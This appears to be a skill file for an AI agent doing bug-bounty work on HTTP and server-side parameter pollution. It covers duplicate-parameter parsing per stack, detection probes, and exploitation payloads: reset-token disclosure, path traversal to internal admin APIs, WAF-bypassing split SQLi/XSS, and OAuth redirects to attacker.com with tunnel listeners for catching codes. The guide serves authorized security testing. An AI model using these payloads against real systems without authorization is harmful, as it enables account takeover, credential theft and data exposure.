---
name: parameter_pollution
description: HTTP and server-side parameter pollution (HPP/SSPP) - duplicate parameters parsed differently by each stack and WAF, %26/%23/%3F/../ injected into values that the backend splices into internal API calls (query string and REST path injection, truncation), JSON key duplication, array-vs-scalar confusion, mixed body/query sources, and abuse in OAuth, payment, reset and share flows
---

# Parameter pollution (HPP and server-side parameter pollution)

Two related bugs. **HTTP parameter pollution (HPP)**: you send the same parameter twice (or in two places) and two components in the chain disagree about which value counts, so one validates a harmless value and another acts on yours. **Server-side parameter pollution (SSPP)**: the front end copies your value into a request it makes to an internal API (query string, path, JSON body) without encoding, so `%26`, `%23`, `%3F`, `../` let you add parameters, cut off the rest, or change the path of that internal call.

It is real when the polluted value crosses a trust boundary: a validator vs a consumer, a WAF vs an app, a public gateway vs an internal API that accepts parameters (`role`, `isAdmin`, `reset_token`, `user_id`, `amount`, `redirect_uri`) the public one never exposes. It is noise when the only effect is a changed value in your own response with no privilege, money, identity or redirect consequence (the 2015-2016 social-share "HPP" reports paid 0-500 and were low severity).

## Attack surface

- **Gateways and BFFs**: a public `/api/users/search?name=x` that builds `GET http://internal/users?name=x&publicOnly=true` or `POST http://users-svc/lookup {"name":"x"}`. Any microservice front end, GraphQL resolver that calls REST, or Next.js/Nuxt server route proxying a backend.
- **Path-templated internal calls**: `GET /api/profile/{username}` becomes `GET http://internal/api/v1/users/{username}/profile`. Your segment lands in a path.
- **Validation followed by action across components**: OAuth `redirect_uri`/`host`/`state`, payment `amount`/`currency`/`callback`, password reset `email`/`token`, MFA `user`, signed-URL generators, WAF then app, CDN then origin, SSO validator then token minting.
- **Reflection points that rebuild URLs or forms**: share buttons, `?u=` links, iframe `src` built from a param, redirect builders, hidden-field templates, "continue" URLs, email links.
- **Multiple input sources**: query + body + cookie + header + path read via a "get param" helper that searches them in a fixed order (`$_REQUEST`, Rails `params`, Laravel `$request->input`, Spring `@RequestParam` + `@ModelAttribute`).
- **Structured data**: JSON with duplicate keys, nested keys, XML with repeated elements, form-encoded `a[]=1&a[b]=2`, GraphQL variables, multipart with repeated field names, comma-joined values.
- **Server-to-server clients**: any `fetch(`${base}/x?id=${id}`)`, `requests.get(url, params=...)` with a pre-built string, `axios` with a manually concatenated URL, `curl_exec` with `"?user=".$_GET['u']`.

## How stacks parse duplicates (memorise; test, do not assume)

| Stack | `?a=1&a=2` gives |
|---|---|
| PHP (`$_GET`, `$_POST`, `$_REQUEST`) | last (`2`). `a[]=1&a[]=2` gives an array |
| Python Flask/Werkzeug `request.args.get` | first (`1`); `getlist` gives all |
| Django `request.GET['a']` / `.get` | last (`2`); `getlist` gives all |
| Python FastAPI/Starlette scalar param | last; typed `list[str]` gives all |
| Node core `querystring` / Express default (`qs`) | array `['1','2']`; `URLSearchParams.get` returns first. A string method on an array (`.toLowerCase`, regex) may throw or coerce, which is a bypass or DoS signal |
| ASP.NET Classic (`Request["a"]`) | joined with comma: `1,2` |
| ASP.NET Core (`StringValues`) | all values; `.ToString()` joins with comma |
| Java Servlet `getParameter` | first; `getParameterValues` gives all. Spring `@RequestParam String` joins with comma, `List<String>` gets all |
| Ruby Rack/Rails | last (`2`); `a[]=` gives array, `a[x]=` gives hash |
| Go `r.FormValue` / `Query().Get` | first; `Query()["a"]` gives all |
| Perl CGI `param` | first in scalar context, all in list context |
| Tornado `get_argument` | last; `get_arguments` all |
| Nginx `$arg_a` / Apache mod_rewrite `%{QUERY_STRING}` | first for `$arg_`; rewrite sees raw string |
| WAFs and proxies | often inspect the first only, or concatenate, or never decode `%26` or JSON dupes |

Other separators and quirks to try: `;` as a separator (Java servlets/Tomcat in some configs, old Python, W3C recommendation; Greenhouse embeds honoured it, so `gh_jid=1;for=other` worked, HackerOne #298265, Slack #335339), `,` joins, `a=1&a.=2`, name case differences (`Amount` vs `amount`), `a%00`, `a[]`, `a[0]`, `a.b`, `a%5B%5D`, a space or `+` in names, PHP converting `.` and space in names to `_` (`a.b=1` becomes `a_b`), repeated names in the body vs the query.

## Detection

Probe in this order against every endpoint that has an identifiable "other component" behind it. Compare to an unmodified baseline response (status, length, body, timing).

| Probe | Signal |
|---|---|
| `?x=1&x=2` and `?x=2&x=1` (swap order) | which value the response reflects or acts on = first/last/joined. Joined `1,2` = ASP.NET/Spring. Error such as `x.split is not a function` = Node array |
| `?x=a&x[]=b`, `?x[]=a`, `?x[k]=a` | type error, 500, or behaviour change = array/hash accepted where a scalar was validated |
| Body and query both set (`POST /y?x=1` body `x=2`) | which source wins; if validation reads one and the action reads the other you have a split |
| `name=foo%23` (URL-encoded `#`) | response identical to `name=` or results change = the `#` truncated a server-side URL, so the backend call lost whatever followed (extra filters, API key, `&publicOnly=true`) |
| `name=foo%26x=1` | no error and same results = extra param ignored; `Invalid parameter x` or a changed result = injected and parsed. Try a known real one (`name=foo%26name=bar`) and watch the last/first rule |
| `name=foo%26x=1%23` | the `%23` removes the trailing server-added parameters; if this changes the output while `%26x=1` alone did not, you have control of the tail |
| `name=foo%3Fx=1`, `name=foo%2F..%2F` | path/query confusion in the internal URL |
| `id=1%2F..%2F2`, `id=../2`, `id=1/../../admin` (path param) | internal path normalisation: you reach another object or another endpoint |
| `id=1%252F..%252F2` (double encoded) | the front end decodes once and the client decodes again |
| `"key":"v1","key":"v2"` in JSON | which duplicate wins (many parsers last, Go `encoding/json` last, Java Jackson last by default, some first; schema validator may check first and handler use last) |
| `name=foo%0d%0aX:1` | CRLF reaching internal HTTP requests (see `header_injection`) |
| Brute-force parameter names after `%26`: `name=foo%26FUZZ=x%23` using ffuf/arjun lists | a name that changes the response or errors differently (`reset_token`, `role`, `admin`, `debug`, `fields`, `include`, `limit`, `user_id`, `internal`, `access_token`, `api_key`) is a hidden internal parameter |

How to tell real from false positive:
- A different response to `%23` could be plain input rejection. Confirm by sending the same bytes in a form the backend would treat literally (`foo%2523` or `foo%26x`) and check the difference between "stripped" and "interpreted".
- Reflection of your duplicate in the page proves nothing alone. You need an action: validation result vs action result differ, a different account/amount/destination is used, or a parameter you could not set directly takes effect.
- Verify on a second request that you understand the rule (swap order, add a third) so you can state the precedence rule.

## Exploitation

### 1. Query-string injection in internal API calls
Front end: `GET /userSearch?name=peter` calls `GET /users?name=peter&publicProfile=true`.
- Override: `name=peter%26publicProfile=false` gives `...name=peter&publicProfile=false&publicProfile=true`. On a first-wins backend the injected flag wins; on last-wins the trailing server value wins and you need truncation.
- Truncate: `name=peter%23` gives `/users?name=peter#&publicProfile=true`, so everything after `#` is a fragment and never sent. Combine: `name=peter%26role=admin%23`.
- Add a field to a field list: `name=peter%26fields=id,email,password_hash%23`, `...%26include=roles`, `...%26debug=1`.
- Reset flows: `username=administrator%26field=reset_token%23` (PortSwigger lab pattern: the internal API has a `field` or `reset_token` query parameter that returns the token instead of sending it by mail).
- Change the target object: `user_id=me%26user_id=1`, `account=mine%26account=victim`.
- Pagination and limits: `%26limit=100000`, `%26page_size=...` against scrapers; `%26tenant=other`.

### 2. REST path injection
Front end builds `/api/private/users/{input}`. Control the segment:
- `../admin` (or `%2e%2e%2f`): `GET /api/private/users/peter/../admin` normalises to `/api/private/admin`. Walk up to find an endpoint with more privilege.
- `..%2fv1%2finternal%2fconfig` when slashes must be encoded to survive the first hop.
- `peter%2f..%2f..%2fadmin%2fusers`, then try appended suffix removal: `peter%3f` (turns the rest into query) or `%23`.
- Try `%2e%2e%3b/` (semicolon path params) against Tomcat/Spring, and `\` on Windows/IIS backends.
- If the response is a different object type, you have an internal path traversal that bypasses front-end authorization. Chain with BOLA: this is `idor` through the gateway.

### 3. Body and JSON injection
- `{"name":"peter"}` spliced into a larger JSON built by string concatenation: `peter","admin":true,"x":"` or `peter\",\"role\":\"admin` depending on escaping. Test `"` and `\` in every string that ends up in an internal JSON body (`"` unescaped = injection).
- Duplicate keys: `{"role":"user","role":"admin"}` or `{"amount":1,"amount":100}`. Validator (first) and handler (last), or a Go gateway and a Python service.
- Type juggling with duplicates: `{"id":1,"id":[1]}`.
- Form-encoded body forwarded as JSON by a gateway: `a=1&a=2` becomes `{"a":["1","2"]}` or `{"a":"2"}`; `a[b]=1` becomes nested objects (see `mass_assignment` and `prototype_pollution`: `__proto__[x]=1`, `constructor[prototype][x]=1`).

### 4. Auth, OAuth, payment, reset
- **Validate one, use another**: Twitter Digits login validated the first `host` against the app's registered domain but used the last to deliver OAuth credentials: `host=https://app.example&host=https://attacker.com` (#114169). Same shape for `redirect_uri`, `return_to`, `callback`, `next`.
- **OAuth**: duplicate `redirect_uri`, `client_id`, `scope`, `response_type`, `state`; `redirect_uri=https://allowed/cb%23@evil` and `%26` splicing into the redirect builder; token endpoint with `client_id` in body and Basic auth header disagreeing; `code` in query and body.
- **Reset and email**: `email=victim@x.com&email=attacker@y.com` (validator takes the first, mailer takes the last or loops over both); `email=victim@x.com%0acc:attacker@y.com`; JSON arrays `{"email":["victim","attacker"]}`; `user=victim&user=attacker` for the token owner vs the sent-to address.
- **Payments**: `amount=100&amount=1`, `price`, `currency`, `quantity`, `coupon`, `callback_url`, `merchant_id`; the cart validates one and the payment-gateway redirect carries another; signed requests where the signature covers the first occurrence but the gateway reads the last (see `webhooks` for signature coverage and `business_logic`).
- **MFA**: `code=wrong&code=right`, `user=me&user=victim` on the verify step; step and session identifiers duplicated.
- **Access control**: `user_id` in both the path and the query; GraphQL variable plus inline literal; `X-Original-URL` vs path (see `proxy_path_confusion`).

### 5. WAF and filter bypass
- Split an attack across duplicates on stacks that join with commas: ASP.NET joins `q=1' union/*&q=*/select...` back into one string while the WAF sees two harmless values. Also JSON key duplication, `a[]=` forms, and `%26` hiding.
- Concatenation XSS/SQLi: on ASP.NET `a=<svg/onl&a=oad=alert(1)>` yields `<svg/onl,oad=alert(1)>`, so combine with comma-tolerant syntax (JS `/*` comments between pieces, SQL `/*,*/`).
- Mixed source: put the clean value in the query (WAF scans it) and the payload in the body (`$_REQUEST` body wins), or vice versa. Add `Content-Type` variants (json, multipart, urlencoded) that the WAF does not parse but the framework does.
- Encode the delimiter: `%26`, `%3B`, `%253B`, `%u0026` (IIS legacy), fullwidth `＆`.

### 6. Reflection-based HPP and XSS
- If a param value is inserted into an attribute/script and filters protect each value separately, use duplicates to split the payload across two reflections (IRCCloud `hostname=…" type=text/javascript> /*&hostname=*/alert(1)`, #150083).
- URL-builders: `?u=https://site/blog?&u=https://attacker` makes a "share" button post the attacker's URL (#105953, #106024); impact is usually low unless it is an auth/redirect value. `gh_jid=795069;for=airbnb` changed which embedded iframe form loaded (#298265, #335339).
- Send-link features that embed your value into a mail or SMS link: `&` and `#` inside a "name" field turn into link parameters.

### 7. Chains to higher impact
- SSPP to reset-token disclosure to account takeover.
- Path injection to internal admin API to privilege escalation or data read.
- Query injection that turns off `publicOnly`, `tenant` or `deleted` filters to mass data exposure.
- HPP on `redirect_uri`/`host` to OAuth code or token theft.
- Duplicate email/user in a reset or invite flow to takeover (see `account_takeover`, `team_and_invitation_flows`).
- Gateway rule bypass to SQLi/XSS/SSRF that the WAF was hiding (then prove that downstream bug).

## Bypasses when something blocks the obvious payload

- Front end encodes `&` and `#` once: try double encoding `%2526`, `%2523`, or an unencoded `&` in JSON strings that get re-serialised.
- Front end strips `../`: use `..%2f`, `%2e%2e/`, `..%5c`, `....//`, `..;/`, or an overlong UTF-8 form on legacy stacks.
- Name filtering: add a trailing delimiter (`%26x=1%26`) so a server-added parameter lands harmlessly; use `%23` when the tail would break the call.
- When `#` is stripped but `?` allowed, use `?` plus a dummy to swallow the rest: `name=peter%3Fdummy=`.
- Unicode normalisation and PHP name mangling: `user.id=1` reaches `user_id`; `user id`; `user[id`.
- If duplicates are collapsed by the front end, send the second value via the other source (body vs query vs header like `X-HTTP-Method-Override`, `X-Forwarded-*`).
- Arrays and objects when scalars are checked: `x[]=a`, `x[$ne]=`, `x[0]=`, JSON `[]`.

## Tooling in Baz's sandbox

- `curl -g -s -i 'https://T/search?name=peter%26x=1%23' -H 'Cookie: ...'` (use `-g` to stop curl globbing `[]`; `--data-urlencode` would double-encode, so write raw for these).
- Python `requests` with a raw prepared URL to control encoding exactly: `requests.Request('GET', url).prepare()` then set `.url` unchanged, or `httpx.Client().build_request(...)`. Compare responses with a baseline and swap order.
- `ffuf -u 'https://T/search?name=peter%26FUZZ=1%23' -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -mc all -fs <baseline-size>` to discover hidden internal parameters; `arjun -u URL -m GET` and `x8 -u URL -w list` find ordinary hidden params (they do not do `%26` splicing, use ffuf for that).
- `interactsh-client` and `cloudflared tunnel --url http://localhost:8088` for the OAuth/redirect cases: set `host`/`redirect_uri` to your public URL and watch for the delivered code or token in the server logs.
- Playwright `browser_*` tools to walk OAuth/payment flows end to end with polluted values while watching the redirect chain.
- Keep a three-row table in your notes per endpoint: sent value order, validator outcome, action outcome.

## Proof standard

- Show both sides: the request with polluted values, and evidence that component A used value 1 while component B used value 2 (different response, different account, different redirect, different email recipient).
- For SSPP: the baseline request, the `%23`/`%26` variants, and the response that carries data or privileges the unmodified call never returned. Name the internal parameter you reached. If you cannot see the internal request, a reproducible differential with a controlled secret value is enough (for example `%26role=admin` changes the reply only when value is `admin`).
- For OAuth/payment: the final redirect `Location` or the amount charged next to the validated value.
- Never use the reset token, other users' data, or admin actions beyond a single minimal read. Use your own two accounts.

## Triage reality

- Paid/high: pollution that yields account takeover, OAuth credential theft, an authorization bypass through an internal API, price/amount tampering, or tenant data exposure. Reset-token disclosure via SSPP is a textbook critical/high.
- Low or informative: cosmetic changes on a marketing page, share-link rewriting, duplicates that only change your own view. Duplicate-parameter handling "differences" without a security consequence get closed.
- Do not claim WAF bypass without demonstrating the downstream payload actually executing.
- Different severity if the internal API requires another credential than the front end: show the credential is added by the server (it is the confused deputy).

## Tells from disclosed reports

- **Validate-first, use-last on a login handoff.** Digits web authentication checked the first `host` against the registered domain and sent OAuth credentials to the last: `host=https://registered&host=https://attacker.com` (X/Digits #114169).
- **Embedded third-party forms honouring `;`.** A careers page copied `gh_jid` into a Greenhouse iframe URL; `?gh_jid=795069;for=airbnb` made the iframe load another company's form (HackerOne #298265, Slack #335339). HTML escaping did not stop it because `;` is a parameter separator on that backend. Test every iframe/embed/third-party URL that includes your parameter.
- **Reflected value split across two copies.** IRCCloud badges page: the same `hostname` twice let `/*` in one copy and `*/` in the other form an XSS payload that single-value filters missed (#150083).
- **Share buttons that rebuild URLs.** `?&u=https://vk.com/...` appended to a page URL changed the `u=` sent to Facebook's sharer (HackerOne #105953, $500; ownCloud #106024). Easy to find, low impact; do not expect more than a bonus unless the URL feeds auth or payment.
- **Server-side parameter pollution as an expert-lab class.** The standard chain is `%26` to add `field=reset_token`, `%23` to cut the trailing parameters, and `../` plus a path to reach an admin-only internal endpoint (PortSwigger API testing, "Exploiting server-side parameter pollution in a query string" and "in a REST URL"). Use that exact order of probing on gateways.
- **Prototype pollution is a different bug with a similar name.** `dot-prop` `set(obj,'__proto__.b',true)` (#719856) and Wistia `E-v1.js` parsing `location.href` (HackerOne #986386, $500) fall under `prototype_pollution`, not here. Do not file HPP for those.
- **Library-level query encoding inconsistency.** curl's `curl_url_set` encoded `=` differently on replace vs append of CURLUPART_QUERY, so the same input yielded two different query strings across code paths (curl #3403880, medium, no bounty). The same differential idea (same input, two serialisers) is worth checking in any SDK that builds query strings.
- **Signature coverage (own knowledge, not from a report I read).** The WooCommerce Simplify gateway signature was an MD5 over only some fields, and the CampTix Instamojo MAC covered the POST body but not the query-string `tix_payment_token` (see `webhooks`). Anything outside the signed bytes is a pollution point.
